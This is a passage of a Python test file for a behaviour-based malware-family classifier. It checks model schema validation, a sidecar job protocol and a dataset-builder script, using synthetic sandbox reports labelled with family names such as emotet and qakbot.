        wrong_schema_path = self.root / "wrong_schema.json"
        model.save_model(str(wrong_schema_path))
        db_path = create_db(
            self.workspace / "wrong_schema.db",
            models=[model_row(1, "trace", wrong_schema_path)],
            registry=[{"model_id": 1, "engine": "trace", "role": "default"}],
        )
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": analysis["features"]}))
        self.assertIn("trace-behavior-v0", str(caught.exception))
        self.assertIn("trace-behavior-v1", str(caught.exception))

        # A model with different feature names.
        import numpy as np
        import pandas as pd
        short = pd.DataFrame(np.zeros((9, 3)), columns=["a", "b", "c"])
        labels = pd.Series([0, 1, 2, 0, 1, 2, 0, 1, 2])
        wrong_features = xgb.XGBClassifier(n_estimators=2, max_depth=1, objective="multi:softprob", eval_metric="mlogloss", tree_method="hist", n_jobs=1)
        wrong_features.fit(short, labels)
        wrong_features.get_booster().set_attr(
            trace_feature_schema=TRACE_FEATURE_SCHEMA,
            trace_class_names=json.dumps(["a", "b", "c"]),
        )
        wrong_features_path = self.root / "wrong_features.json"
        wrong_features.save_model(str(wrong_features_path))
        db2 = create_db(
            self.workspace / "wrong_features.db",
            models=[model_row(1, "trace", wrong_features_path)],
            registry=[{"model_id": 1, "engine": "trace", "role": "default"}],
        )
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db2, payload={"features": analysis["features"]}))
        self.assertIn("does not match trace-behavior-v1", str(caught.exception))

        # A model with no class names anywhere.
        no_classes_path = self.root / "no_classes.json"
        model2 = xgb.XGBClassifier()
        model2.load_model(candidate["model_path"])
        model2.get_booster().set_attr(trace_class_names=None)
        model2.save_model(str(no_classes_path))
        db3 = create_db(
            self.workspace / "no_classes.db",
            models=[model_row(1, "trace", no_classes_path)],
            registry=[{"model_id": 1, "engine": "trace", "role": "default"}],
        )
        with self.assertRaises(JobError) as caught:
            run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db3, payload={"features": analysis["features"]}))
        self.assertIn("no recorded family class names", str(caught.exception))

    def test_manifest_classes_fallback_when_booster_attribute_absent(self):
        candidate = self._train_fixture_candidate()
        import xgboost as xgb
        model = xgb.XGBClassifier()
        model.load_model(candidate["model_path"])
        model.get_booster().set_attr(trace_class_names=None)
        stripped_path = Path(candidate["model_path"]).parent / "stripped_model.json"
        model.save_model(str(stripped_path))
        # The co-located manifest.json supplies classes as fallback.
        db_path = create_db(
            self.workspace / "fallback.db",
            models=[model_row(1, "trace", stripped_path)],
            registry=[{"model_id": 1, "engine": "trace", "role": "default"}],
        )
        analysis = analyze_report(make_report("fallback", "qakbot", calls=family_calls("qakbot", 3)))
        result = run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": analysis["features"]}))
        self.assertEqual(result["predicted_family"], "qakbot")
        self.assertEqual(result["model"]["class_count"], 3)

    def test_manifest_classes_fallback_via_model_row_manifest_path(self):
        candidate = self._train_fixture_candidate()
        import xgboost as xgb
        model = xgb.XGBClassifier()
        model.load_model(candidate["model_path"])
        model.get_booster().set_attr(trace_class_names=None)
        isolated = self.root / "isolated" / "model.json"
        isolated.parent.mkdir(parents=True)
        model.save_model(str(isolated))
        manifest = json.loads(Path(candidate["manifest_path"]).read_text(encoding="utf-8"))
        manifest_path = self.root / "isolated" / "custom_manifest.json"
        manifest_path.write_text(json.dumps(manifest), encoding="utf-8")
        row = model_row(1, "trace", isolated)
        row["manifest_path"] = str(manifest_path)
        db_path = create_db(
            self.workspace / "manifest_path.db",
            models=[row],
            registry=[{"model_id": 1, "engine": "trace", "role": "default"}],
        )
        analysis = analyze_report(make_report("manifest", "agenttesla", calls=family_calls("agenttesla")))
        result = run_trace_test(make_ctx(self.workspace, kind="trace_test", db_path=db_path, payload={"features": analysis["features"]}))
        self.assertEqual(result["predicted_family"], "agenttesla")


# ---------------------------------------------------------------------------
# Sidecar protocol
# ---------------------------------------------------------------------------
class TraceProtocolTests(TraceTempCase):
    def run_sidecar(self, raw: str, *, timeout: int = 180):
        environment = os.environ.copy()
        environment["PYTHONUTF8"] = "1"
        environment["PYTHONIOENCODING"] = "utf-8"
        return subprocess.run(
            [sys.executable, str(ENGINE_MAIN)],
            input=raw,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            env=environment,
            check=False,
        )

    def test_capabilities_report_trace_contract_without_changing_tools(self):
        completed = self.run_sidecar(json.dumps({"job_id": "job-trace-cap", "action": "capabilities"}) + "\n")
        self.assertEqual(completed.returncode, 0, completed.stderr)
        events = parse_protocol_lines(completed.stdout)
        self.assertEqual([event["type"] for event in events], ["result", "done"])
        data = events[0]["data"]
        self.assertEqual(set(data["tools"]), {"wevtutil", "powershell", "volatility", "volatility_prefix"})
        trace = data["trace"]
        self.assertEqual(trace["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(trace["feature_count"], 84)
        self.assertTrue(trace["family_only"])
        self.assertFalse(trace["extract_requires_model"])
        self.assertTrue(trace["scoring_requires_active_model"])
        self.assertEqual(trace["label_source_modes"], ["auto", "avclass", "cape", "embedded"])

    def test_trace_extract_job_runs_through_sidecar_protocol(self):
        path = write_report(self.root, "proto.json", make_report("proto-1", "agenttesla"))
        request = {
            "job_id": "job-trace-extract",
            "kind": "trace_extract",
            "payload": {"path": str(path)},
            "workspace": str(self.root),
            "project_root": str(self.root),
        }
        completed = self.run_sidecar(json.dumps(request) + "\n")
        self.assertEqual(completed.returncode, 0, completed.stderr)
        events = parse_protocol_lines(completed.stdout)
        self.assertTrue(all(event["job_id"] == "job-trace-extract" for event in events))
        self.assertEqual(events[-1], {"type": "done", "job_id": "job-trace-extract", "ok": True})
        result = [event for event in events if event["type"] == "result"][0]["data"]
        self.assertEqual(result["mode"], "single")
        self.assertEqual(result["label"], "agenttesla")
        self.assertEqual(len(result["features"]), 84)
        self.assertNotIn("Traceback", completed.stderr)

    def test_trace_test_without_active_model_reports_job_error(self):
        report = make_report("proto-none", "emotet")
        request = {
            "job_id": "job-trace-none",
            "kind": "trace_test",
            "payload": {"features": analyze_report(report)["features"]},
            "workspace": str(self.root),
            "project_root": str(self.root),
            "db_path": str(create_db(self.root / "empty.db")),
        }
        completed = self.run_sidecar(json.dumps(request) + "\n")
        self.assertEqual(completed.returncode, 1, completed.stderr)
        events = parse_protocol_lines(completed.stdout)
        self.assertEqual([event["type"] for event in events], ["phase", "error", "done"])
        self.assertIn("No active Behavior Trace model", events[1]["message"])
        self.assertFalse(events[2]["ok"])
        self.assertNotIn("Traceback", completed.stderr)


# ---------------------------------------------------------------------------
# Offline feature-store builder script (repo-root scripts/, not shipped)
# ---------------------------------------------------------------------------
SCRIPT_PATH = ENGINE_DIR.parents[1] / "scripts" / "build_trace_dataset.py"


class TraceDatasetBuilderScriptTests(TraceTempCase):
    def run_script(self, *args: str, timeout: int = 240):
        environment = os.environ.copy()
        environment["PYTHONUTF8"] = "1"
        environment["PYTHONIOENCODING"] = "utf-8"
        return subprocess.run(
            [sys.executable, str(SCRIPT_PATH), *args],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
            env=environment,
            cwd=str(self.root),
            check=False,
        )

    def test_script_builds_resumes_and_trains_from_jsonl_and_csv_gz(self):
        self.assertTrue(SCRIPT_PATH.is_file(), SCRIPT_PATH)
        dataset_root = self.root / "script_build"
        reports_dir, _ = make_dataset(dataset_root, per_family=3, embedded=False)
        # Duplicate sample under a nested path, an unlabeled report and a broken report.
        write_report(reports_dir / "nested", "dup.json", make_report("emotet-0", "emotet", calls=family_calls("emotet", 0)))
        write_report(reports_dir, "unlabeled.json", make_report("script-unlabeled", None))
        (reports_dir / "broken.json").write_text("{broken", encoding="utf-8")
        (reports_dir / "volume.7z").write_bytes(b"7z-ignored")

        output = self.root / "out" / "store.jsonl"
        completed = self.run_script(str(reports_dir), "-o", str(output), "--progress-every", "0")
        self.assertEqual(completed.returncode, 0, completed.stderr)
        summary = json.loads(completed.stdout)
        self.assertEqual(summary["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(summary["feature_count"], 84)
        self.assertEqual(summary["total_files"], 12)
        self.assertEqual(summary["files_examined"], 12)
        self.assertEqual(summary["rows_written_this_run"], 9)
        self.assertEqual(summary["rows_in_output"], 9)
        self.assertEqual(summary["skipped_duplicate_rows"], 1)
        self.assertEqual(summary["unlabeled"], 1)
        self.assertEqual(summary["failed_parse"], 1)
        self.assertEqual(summary["label_counts"], {"agenttesla": 3, "emotet": 3, "qakbot": 3})
        self.assertEqual(summary["label_source_counts"], {"consensus_avclass": 9})
        self.assertEqual(len(summary["consensus_files"]), 1)
        self.assertTrue(summary["consensus_files"][0].endswith("reports_consensus_label.json"))
        self.assertTrue(any(".7z archive(s) are present" in item for item in summary["warnings"]))
        self.assertEqual(output.read_text(encoding="utf-8").splitlines().__len__(), 9)
        first_row = json.loads(output.read_text(encoding="utf-8").splitlines()[0])
        self.assertEqual(set(first_row), {"sample_sha256", "label", "label_source", "report_sha256", "source", "features"})
        self.assertEqual(len(first_row["features"]), 84)
        self.assertTrue(any("failed to parse" in item for item in summary["warnings"]))

        # Resume: imported files are skipped by source + report digest without parsing; only the broken file retries.
        resumed = self.run_script(str(reports_dir), "-o", str(output), "--progress-every", "0")
        self.assertEqual(resumed.returncode, 0, resumed.stderr)
        resumed_summary = json.loads(resumed.stdout)
        self.assertEqual(resumed_summary["rows_written_this_run"], 0)
        self.assertEqual(resumed_summary["rows_in_output"], 9)
        self.assertEqual(resumed_summary["existing_rows_before"], 9)
        self.assertEqual(resumed_summary["resumed_files"], 9)
        self.assertEqual(resumed_summary["failed_parse"], 1)
        self.assertEqual(resumed_summary["unlabeled"], 1)
        self.assertEqual(resumed_summary["skipped_existing_rows"], 1)
        self.assertEqual(resumed_summary["skipped_duplicate_rows"], 0)
        self.assertEqual(resumed_summary["files_examined"], 12)

        # CSV.gz with a chunk limit, then resume the rest.
        csv_output = self.root / "out" / "store.csv.gz"
        chunk = self.run_script(str(reports_dir), "-o", str(csv_output), "--progress-every", "0", "--max-files", "4")
        self.assertEqual(chunk.returncode, 0, chunk.stderr)
        chunk_summary = json.loads(chunk.stdout)
        self.assertEqual(chunk_summary["format"], "csv")
        self.assertTrue(chunk_summary["gzip"])
        self.assertEqual(chunk_summary["files_examined"] + chunk_summary["not_examined"], 12)
        self.assertLessEqual(chunk_summary["rows_written_this_run"], 4)
        self.assertTrue(any("--max-files=4" in item for item in chunk_summary["warnings"]))
        first_batch_rows = chunk_summary["rows_in_output"]

        rest = self.run_script(str(reports_dir), "-o", str(csv_output), "--progress-every", "0")
        self.assertEqual(rest.returncode, 0, rest.stderr)
        rest_summary = json.loads(rest.stdout)
        self.assertEqual(rest_summary["existing_rows_before"], first_batch_rows)
        self.assertEqual(rest_summary["rows_in_output"], 9)
        self.assertEqual(rest_summary["rows_written_this_run"], 9 - first_batch_rows)
        self.assertEqual(rest_summary["resumed_files"], first_batch_rows)
        self.assertEqual(rest_summary["not_examined"], 0)

        # The trainer consumes the builder's JSONL and CSV.GZ outputs directly.
        jsonl_train = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(output), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(jsonl_train["rows"], 9)
        self.assertEqual(jsonl_train["class_count"], 3)
        self.assertEqual(jsonl_train["skipped"], {"invalid_sample_sha256": 0, "unlabeled": 0, "excluded_label": 0})
        csv_train = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(csv_output), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(csv_train["rows"], 9)
        self.assertEqual(csv_train["class_count"], 3)

        # --no-resume rewrites the JSONL output from scratch.
        fresh = self.run_script(str(reports_dir), "-o", str(output), "--progress-every", "0", "--no-resume")
        self.assertEqual(fresh.returncode, 0, fresh.stderr)
        fresh_summary = json.loads(fresh.stdout)
        self.assertEqual(fresh_summary["rows_written_this_run"], 9)
        self.assertEqual(fresh_summary["rows_in_output"], 9)
        self.assertEqual(fresh_summary["resumed_files"], 0)

        # JSONL.gz output is also supported and readable by the trainer.
        gz_output = self.root / "out" / "store.jsonl.gz"
        gz_run = self.run_script(str(reports_dir), "-o", str(gz_output), "--progress-every", "0")
        self.assertEqual(gz_run.returncode, 0, gz_run.stderr)
        gz_train = run_train_trace(make_ctx(
            self.workspace, kind="trace_train",
            payload={"dataset_path": str(gz_output), "params": {"n_estimators": 6, "max_depth": 2}},
        ))
        self.assertEqual(gz_train["rows"], 9)

    def test_script_external_labels_and_label_source_modes(self):
        dataset_root = self.root / "script_labels"
        reports_dir, _ = make_dataset(dataset_root, per_family=2, embedded=True)
        labels = self.root / "labels.json"
        override = {sha("agenttesla-0"): {"family": "OverrideFamily"}, sha("emotet-1"): "secondfamily"}
        labels.write_text(json.dumps(override), encoding="utf-8")
        output = self.root / "labelled.jsonl"
        completed = self.run_script(
            str(reports_dir), "-o", str(output), "--progress-every", "0", "--labels", str(labels),
        )
        self.assertEqual(completed.returncode, 0, completed.stderr)
        summary = json.loads(completed.stdout)
        self.assertTrue(summary["external_labels_used"])
        self.assertEqual(summary["external_label_count"], 2)
        self.assertEqual(summary["label_source_counts"], {"embedded_avclass": 4, "external_labels": 2})
        self.assertEqual(summary["label_counts"]["overridefamily"], 1)
        self.assertEqual(summary["label_counts"]["secondfamily"], 1)
        self.assertEqual(sum(summary["label_counts"].values()), 6)

        # Single-file input with explicit consensus labels and --label-source cape.
        single = reports_dir / "agenttesla-0.json"
        consensus = self.root / "consensus.json"
        consensus.write_text(json.dumps({sha("agenttesla-0"): {"avclass": "AvFam", "cape": "CapeFam"}}), encoding="utf-8")
        single_out = self.root / "single.jsonl"
        single_run = self.run_script(
            str(single), "-o", str(single_out), "--progress-every", "0",
            "--consensus-labels", str(consensus), "--label-source", "cape",
        )
        self.assertEqual(single_run.returncode, 0, single_run.stderr)
        single_summary = json.loads(single_run.stdout)
        self.assertEqual(single_summary["rows_written_this_run"], 1)
        self.assertEqual(single_summary["label_counts"], {"capefam": 1})
        self.assertEqual(single_summary["label_source_counts"], {"consensus_cape": 1})
        row = json.loads(single_out.read_text(encoding="utf-8").strip())
        self.assertEqual(row["label"], "capefam")
        self.assertEqual(row["label_source"], "consensus_cape")
        self.assertEqual(row["source"], single.name)

    def test_script_rejects_bad_inputs_and_corrupt_resume_state(self):
        archive = self.root / "volume.7z"
        archive.write_bytes(b"7z\xbc\xaf\x27\x1c")
        crashed = self.run_script(str(archive), "-o", str(self.root / "x.jsonl"))
        self.assertEqual(crashed.returncode, 2)
        self.assertIn("7z", crashed.stderr)
        self.assertIn("infected", crashed.stderr)

        reports_dir, _ = make_dataset(self.root / "bad_inputs", per_family=1, embedded=True)
        bad_out = self.run_script(str(reports_dir), "-o", str(self.root / "store.txt"))
        self.assertEqual(bad_out.returncode, 2)
        self.assertIn("Unsupported output name", bad_out.stderr)

        missing = self.run_script(str(self.root / "does-not-exist"), "-o", str(self.root / "x.jsonl"))
        self.assertEqual(missing.returncode, 2)
        self.assertIn("not found", missing.stderr)

        empty = self.root / "empty_dir"
        empty.mkdir()
        no_reports = self.run_script(str(empty), "-o", str(self.root / "x.jsonl"))
        self.assertEqual(no_reports.returncode, 2)
        self.assertIn("No JSON report files", no_reports.stderr)

        corrupt = self.root / "corrupt.jsonl"
        corrupt.write_text("{not json\n", encoding="utf-8")
        corrupt_run = self.run_script(str(reports_dir), "-o", str(corrupt))
        self.assertEqual(corrupt_run.returncode, 2)
        self.assertIn("--no-resume", corrupt_run.stderr)
        # --no-resume replaces the corrupt file.
        rebuilt = self.run_script(str(reports_dir), "-o", str(corrupt), "--progress-every", "0", "--no-resume")
        self.assertEqual(rebuilt.returncode, 0, rebuilt.stderr)
        self.assertEqual(json.loads(rebuilt.stdout)["rows_in_output"], 3)


if __name__ == "__main__":
    unittest.main()
